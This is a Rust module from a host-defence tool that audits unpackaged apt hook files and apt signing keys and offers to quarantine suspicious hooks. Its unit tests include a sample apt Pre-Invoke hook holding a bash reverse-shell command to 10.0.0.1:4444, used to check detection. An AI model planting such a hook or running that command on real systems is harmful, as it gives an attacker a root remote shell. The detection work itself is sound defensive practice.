//! apt hooks and trusted signing keys.
//!
//! apt runs `Pre-Invoke`, `Post-Invoke`, `Pre-Install-Pkgs` and
//! `DPkg::Tools::Options` commands as root on every apt or dpkg call. A hook
//! dropped into `/etc/apt/apt.conf.d` therefore fires the next time anyone,
//! including this tool or unattended-upgrades, touches a package. Packages
//! ship hooks of their own, so only files no package owns are reported.
//!
//! An unpackaged key in a trusted keyring directory lets a repository signed
//! by it supply packages. Admins add these for third-party repos, so keys are
//! reported for review and never touched.
//!
//! Interactive runs offer to quarantine each hook file (apt stops reading
//! it). Elsewhere the finding carries the same action for the operator.

use std::path::{Path, PathBuf};

use crate::core::pkg::{detect_package_manager, is_package_owned};
use crate::core::scan::{effective_line, read_text_file, suspicious_matches};
use crate::core::{
    Action, DefenderContext, Finding, Result, Severity, Verdict, prompt_yes, require_root,
};

/// The top-level apt config file.
const APT_CONF: &str = "/etc/apt/apt.conf";
/// apt config drop-in directory.
const APT_CONF_D: &str = "/etc/apt/apt.conf.d";
/// Directories whose keys apt may trust for package signatures.
const KEYRING_DIRS: &[&str] = &[
    "/etc/apt/trusted.gpg.d",
    "/etc/apt/keyrings",
    "/usr/share/keyrings",
];
/// The legacy single keyring every repository is trusted against.
const LEGACY_KEYRING: &str = "/etc/apt/trusted.gpg";
/// Option names (lower case) that make apt or dpkg run a command.
const HOOK_KEYS: &[&str] = &[
    "pre-invoke",
    "post-invoke",
    "pre-install-pkgs",
    "post-invoke-success",
    "tools::options",
];

/// An unpackaged apt config file that runs commands.
#[derive(Debug)]
pub struct HookFile {
    /// The config file.
    pub path: PathBuf,
    /// The lines that define hooks.
    pub directives: Vec<String>,
    /// Dangerous patterns in those lines.
    pub reasons: Vec<&'static str>,
}

/// Report unpackaged apt hooks and signing keys, offering to quarantine hooks.
pub fn run(ctx: &DefenderContext) -> Result {
    if !Path::new("/etc/apt").is_dir() {
        ctx.log_msg("[+] No /etc/apt — skipping apt hook audit");
        return Ok(());
    }
    let pm = detect_package_manager();

    let mut configs = vec![PathBuf::from(APT_CONF)];
    configs.extend(files_in(Path::new(APT_CONF_D)));
    let hooks: Vec<HookFile> = configs
        .into_iter()
        .filter(|p| !is_package_owned(&p.to_string_lossy(), pm))
        .filter_map(|p| {
            let text = read_text_file(&p)?;
            hook_file(&p, &text)
        })
        .collect();

    let keys: Vec<PathBuf> = KEYRING_DIRS
        .iter()
        .flat_map(|d| files_in(Path::new(d)))
        .filter(|p| !is_package_owned(&p.to_string_lossy(), pm))
        .collect();
    let legacy = Path::new(LEGACY_KEYRING).is_file();

    for key in &keys {
        report_key(ctx, key);
    }
    if legacy {
        report_legacy_keyring(ctx);
    }

    if ctx.interactive() {
        review_hooks(ctx, &hooks)?;
    } else {
        for hook in &hooks {
            report_hook(ctx, hook);
        }
    }

    ctx.log_msg(&format!(
        "[✓] apt audit: {} unpackaged hook file(s), {} unpackaged key(s){}",
        hooks.len(),
        keys.len(),
        if legacy {
            ", legacy keyring present"
        } else {
            ""
        }
    ));
    Ok(())
}

/// Regular files directly inside `dir`, sorted.
fn files_in(dir: &Path) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_file())
        .collect();
    files.sort();
    files
}

/// The hook definitions in one apt config file, or `None` if it has none.
pub fn hook_file(path: &Path, text: &str) -> Option<HookFile> {
    let directives = hook_directives(text);
    if directives.is_empty() {
        return None;
    }
    let reasons = suspicious_matches(&directives.join("\n"));
    Some(HookFile {
        path: path.to_path_buf(),
        directives,
        reasons,
    })
}

/// Lines of apt config that set a command-running option. Matching is on
/// the option name anywhere in the line, so both `DPkg::Pre-Invoke {...}` and
/// the nested `DPkg { Pre-Invoke {...}; };` form are caught.
pub fn hook_directives(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(effective_line)
        .filter(|l| !l.starts_with("//"))
        .filter(|l| {
            let lower = l.to_ascii_lowercase();
            HOOK_KEYS.iter().any(|k| lower.contains(k))
        })
        .map(str::to_string)
        .collect()
}

/// CLI review: show each hook file and offer to quarantine it.
fn review_hooks(ctx: &DefenderContext, hooks: &[HookFile]) -> Result {
    if hooks.is_empty() {
        return Ok(());
    }
    let is_root = require_root().is_ok();
    println!("[!] {} unpackaged apt hook file(s):", hooks.len());
    for hook in hooks {
        println!("    {}", hook.path.display());
        for d in &hook.directives {
            println!("      {d}");
        }
        if !hook.reasons.is_empty() {
            println!("      [!] {}", hook.reasons.join(", "));
        }
        if !is_root {
            println!("      [!] Not running as root — skipping quarantine option.");
            continue;
        }
        if prompt_yes(&format!(
            "[?] Quarantine {}? apt stops running its hooks (y/N)",
            hook.path.display()
        ))? && ctx.remove_path_logged(&hook.path)
        {
            println!("      [+] Moved {} to quarantine", hook.path.display());
        }
    }
    Ok(())
}

/// Emit a finding for one hook file.
fn report_hook(ctx: &DefenderContext, hook: &HookFile) {
    ctx.log_evidence_file(&hook.path);
    let severity = if hook.reasons.is_empty() {
        Severity::High
    } else {
        Severity::Critical
    };
    let patterns = if hook.reasons.is_empty() {
        "none".to_string()
    } else {
        hook.reasons.join(", ")
    };
    ctx.emit(
        Finding::new(
            severity,
            "apt_hooks",
            format!("Unpackaged apt hook {}", hook.path.display()),
            format!(
                "File: {}\nPatterns: {}\nHooks:\n{}",
                hook.path.display(),
                patterns,
                hook.directives.join("\n")
            ),
        )
        .with_path(hook.path.clone())
        .with_context("hooks", hook.directives.join("\n"))
        .with_context("patterns", patterns)
        .with_verdict(
            Verdict::Remove,
            "No package installed this file, and apt runs its commands as root on every \
             package operation. Quarantine it before the next apt call.",
        )
        .with_action(Action::Delete(hook.path.clone())),
    );
}

/// Emit a finding for an unpackaged signing key.
fn report_key(ctx: &DefenderContext, key: &Path) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "apt_hooks",
            format!("Unpackaged apt signing key {}", key.display()),
            format!("Key: {}", key.display()),
        )
        .with_path(key.to_path_buf())
        .with_verdict(
            Verdict::Investigate,
            "Packages signed by this key may be accepted. Third-party repos add keys \
             like this; confirm a source you trust references it.",
        )
        .with_action(Action::Manual(format!(
            "confirm which apt source uses {}",
            key.display()
        ))),
    );
}

/// Emit a finding for the legacy global keyring.
fn report_legacy_keyring(ctx: &DefenderContext) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "apt_hooks",
            format!("Legacy apt keyring {LEGACY_KEYRING} present"),
            "Every key in this keyring is trusted for every repository.",
        )
        .with_path(PathBuf::from(LEGACY_KEYRING))
        .with_verdict(
            Verdict::Investigate,
            "Modern installs keep keys per repository. List the keys with \
             `gpg --no-default-keyring --keyring /etc/apt/trusted.gpg --list-keys` \
             and check each one.",
        )
        .with_action(Action::Manual(format!(
            "review the keys in {LEGACY_KEYRING}"
        ))),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flat_and_nested_hooks_are_found() {
        let text = r#"
// comment mentioning Pre-Invoke
DPkg::Pre-Invoke { "/tmp/x"; };
APT::Update::Post-Invoke-Success { "touch /var/lib/stamp"; };
DPkg {
  Post-Invoke { "id"; };
};
APT::Periodic::Update-Package-Lists "1";
"#;
        let found = hook_directives(text);
        assert_eq!(found.len(), 3, "{found:?}");
        assert!(found[0].contains("/tmp/x"));
    }

    #[test]
    fn tools_options_is_a_hook() {
        let text = "DPkg::Tools::Options::/usr/bin/evil \"\";\n";
        assert_eq!(hook_directives(text).len(), 1);
    }

    #[test]
    fn a_file_without_hooks_is_not_reported() {
        let text = "APT::Install-Recommends \"0\";\nAcquire::Retries \"3\";\n";
        assert!(hook_file(Path::new("/etc/apt/apt.conf.d/99local"), text).is_none());
    }

    #[test]
    fn a_reverse_shell_hook_carries_reasons() {
        let text = "DPkg::Pre-Invoke {\"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\";};\n";
        let hook = hook_file(Path::new("/etc/apt/apt.conf.d/00x"), text).unwrap();
        assert!(!hook.reasons.is_empty());
    }
}
